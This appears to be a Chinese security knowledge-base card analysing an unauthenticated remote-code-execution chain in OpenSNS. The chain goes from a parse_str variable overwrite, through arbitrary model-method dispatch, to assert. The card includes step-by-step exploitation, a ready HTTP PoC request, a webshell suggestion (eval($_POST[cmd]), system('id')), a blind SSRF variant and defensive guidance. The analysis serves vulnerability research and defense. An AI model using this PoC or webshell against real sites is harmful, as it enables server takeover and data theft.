---
id: web-php-rce-opensns-sharebox-query-varcov-arbitrary-model-method-assert
title: OpenSNS 前台 shareBox 的 query 变量覆盖到任意模型 public 方法调用，Schedule runSchedule 经 _validationFieldItem 用 assert 执行任意代码
type: scenario
domain: web
path: web/php/rce
technique: opensns-sharebox-query-varcov-model-dispatch-assert-rce
tags:
- php
- opensns
- thinkphp
- cms
- rce
- variable-overwrite
- parse-str
- model-dispatch
- assert
- source-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V891
  verified_at: '2026-11-17T05:23:48+08:00'
  notes: 已对照原文与26张截图核对：shareBox urldecode+parse_str 变量覆盖、assign(parse_array)、W/R/A 到 ShareWidget::fetchShare、D('Weibo/Share')->getInfo、D(app/model)->method(id) 分派、Common/Schedule::runSchedule 的 explode('->')+parse_str(args)+D($method[0])->$method[1]($args,$schedule)、_validationFieldItem 的 call_user_func_array($val[1],$args) 全部与截图一致；payload 与截图 URL 完全一致，phpinfo 5.6.9 实测
url: /docs/web/php/rce/web-php-rce-opensns-sharebox-query-varcov-arbitrary-model-method-assert/
draft: false
kb_aliases:
- OpenSNS RCE
- OpenSNS 前台 RCE
- shareBox 变量覆盖
- parse_str 变量覆盖
- runSchedule assert
- _validationFieldItem
- 任意模型方法调用
- ThinkPHP3 Model D 函数
---

## 一句话结论

OpenSNS（基于 ThinkPHP 3、仅支持 PHP 5）前台 `?s=weibo/share/shareBox` 把 GET 的 `query` 参数 `urldecode` 后直接 `parse_str` 成数组并作为模板变量传入 Widget，最终由 `ShareModel::getInfo` 用该数组里的 `app/model/method/id` 动态实例化任意模型并调用其 public 方法；选择 `Common/Schedule` 模型的 `runSchedule`，再借基类 `Think\Model::_validationFieldItem` 的 `call_user_func_array($val[1], $args)`，把第一个参数设为 `assert`、待执行代码放进 `args` 解析结果，即可在 PHP 5 下未授权执行任意代码。

## 原理

- **入口与变量覆盖**：`ShareController::shareBox()` 中 `$query = urldecode(I('get.query','','text')); parse_str($query, $array); $this->assign('parse_array', $array); $this->display(T('Weibo@default/Widget/share/sharebox'));`。`query` 参数里可再带 `&` 分隔的多组键值，被 `parse_str` 解析成嵌套数组（如 `id[method]=...`），完全由请求方控制。
- **模板到 Widget**：`sharebox` 模板调用 `W('Weibo/Share/fetchShare', array('param'=>$parse_array))`；`W()` 转 `R($name,$data,'Widget')`，`R()` 通过 `A($module,'Widget')` 实例化 `Weibo\Widget\ShareWidget` 并 `call_user_func_array` 调 `fetchShare`。
- **任意模型方法分派**：`ShareWidget::fetchShare` → `assignFetch` → `D('Weibo/Share')->getInfo($param)`；`ShareModel::getInfo($param)` 在 `$param['app']、$param['model']、$param['method']` 均非空时执行：
  `$info = D($param['app'].'/'.$param['model'])->$param['method']($param['id']);`
  即按请求构造模型类名、按请求调用其 public 方法，并把 `$param['id']` 作为唯一实参——这就是“任意模型 public 方法 + 单参数”的分派原语。
- **转到可执行 sink**：选择模型 `Common/Schedule` 的 `runSchedule($schedule)`：当 `$schedule['status']==1` 时，`$method = explode('->', $schedule['method'])`、`parse_str($schedule['args'], $args)`，然后执行 `D($method[0])->$method[1]($args, $schedule)`。把 `id[method]` 设为 `->_validationFieldItem`，`explode('->')` 得到 `['', '_validationFieldItem']`，`D('')` 返回基类 `new Think\Model`，于是以基类实例调用保护方法 `_validationFieldItem($args, $schedule)`（子类/外部可通过该模型调用到父类保护方法）。
- **assert 代码执行**：`_validationFieldItem($data,$val)` 中 `switch (strtolower(trim($val[4])))` 命中 `case 'function'` 时，`$args` 取 `$val[6]`（不传则为空数组），随后 `array_unshift($args, $data[$val[0]])`；因 `$val[0]='jiang'` 且 `$data` 来自 `parse_str('jiang=phpinfo()')`，`$data['jiang']='phpinfo()'` 被压入参数数组；最后 `call_user_func_array($val[1], $args)` 调用 `assert('phpinfo()')`。PHP 5 的 `assert` 会把字符串当代码执行，构成任意代码执行。
- **环境要求**：OpenSNS 基于 TP3 且仅支持 PHP 5，`assert` 的可执行字符串语义是链条成立的关键；PHP 7 起 `assert` 不再 eval 字符串（改写为 `assert($val[1])` 只能得到布尔/异常），该具体 payload 失效。

## 触发条件

- 目标为 OpenSNS（ThinkPHP 3，PHP 5 运行环境），存在前台 `weibo/share/shareBox` 路由与对应 Widget/模板。
- 攻击者无需登录，可访问 `index.php?s=weibo/share/shareBox`。
- 可用的模型方法：`Common/Schedule::runSchedule` 与基类 `_validationFieldItem` 未被修改/加固；`assert` 未被禁用（PHP 5 默认可用）。
- 目标未对 `query` 参数的结构与动态模型调用做白名单/拦截。

## 利用步骤

1. 确认入口可访问：`GET /index.php?s=weibo/share/shareBox`。
2. 构造 `query` 参数，使其 `parse_str` 后得到 `app=Common&model=Schedule&method=runSchedule&id[...]`；其中 `id` 数组即 `runSchedule($schedule)` 的 `$schedule`。
3. 设置 `id[method]=->_validationFieldItem`、`id[status]=1`、`id[4]=function`、`id[1]=assert`、`id[args]=jiang=phpinfo()`、`id[0]=jiang`。
4. 发送请求；`runSchedule` 调 `D('')->_validationFieldItem($args,$schedule)`，最终 `assert('phpinfo()')` 执行。
5. 验证：响应中输出 phpinfo 页面（原文截图确认 PHP 5.6.9 环境）。
6. 把 `phpinfo()` 换成任意 PHP 代码/一句话木马（如 `eval($_POST[cmd])` 或 `system('id')`）继续利用。

## PoC

```http
GET /index.php?s=weibo/share/shareBox&query=app=Common%26model=Schedule%26method=runSchedule%26id[method]=-%3E_validationFieldItem%26id[status]=1%26id[4]=function%26id[1]=assert%26id[args]=jiang=phpinfo()%26id[0]=jiang HTTP/1.1
Host: target
```

`query` 解码后等价于：

```
app=Common&model=Schedule&method=runSchedule&id[method]=->_validationFieldItem&id[status]=1&id[4]=function&id[1]=assert&id[args]=jiang=phpinfo()&id[0]=jiang
```

### 变体：盲 SSRF

同一分派原语可调用其他模型方法。`Admin/Curl` 模型的 `curl($url)` 直接 `curl_init` + `CURLOPT_URL=$url`，并 `CURLOPT_FOLLOWLOCATION=true`、关闭 SSL 校验；原文用它打本机：

```http
GET /index.php?s=weibo/share/shareBox&query=app=Admin%26model=Curl%26method=curl%26id=http://127.0.0.1/ HTTP/1.1
Host: target
```

无回显（响应不返回 curl 结果），属于盲 SSRF，可用于探测/请求内网地址；需与其他外带或副作用手段结合。

## 变体与关联

- 任意模型 public 方法的单参数分派还可尝试其他模型中的危险 sink（文件写、数据库、命令执行等），原文只给出 `runSchedule` 的 assert 链与 `Curl` 的 SSRF。
- 与库内 PHP 变量覆盖类卡对比：`parse_str` 直接解析用户输入并进入模板/动态调用是关键；本卡产品为 OpenSNS，TP3 的 `D()/A()/R()/W()` 动态分派是 TP 系 CMS 常见被滥用面。
- 后台还有主题打包下载穿越、主题 zip 上传解压等点（见关联卡/原文）；与本卡前台链无直接依赖。

## 检测与防御

- 不要对用户输入直接 `parse_str` 后传入模板/动态分派；`query` 只接受固定字段的白名单。
- 禁止用请求参数构造模型类名/方法名：使用显式映射白名单，禁止调用保护方法；`D()/A()` 调用前校验类名与 action 合法性。
- PHP 5 中禁用 `assert` 的字符串执行/升级到 PHP 7+；`disable_functions` 限制 `assert` 与危险函数。
- WAF/审计关注 `query=` 中的 `%26`（编码的 `&`）、`id[`、`method`、`assert`、`call_user_func` 等特征；RASP 可 hook `call_user_func_array` 与动态方法调用。
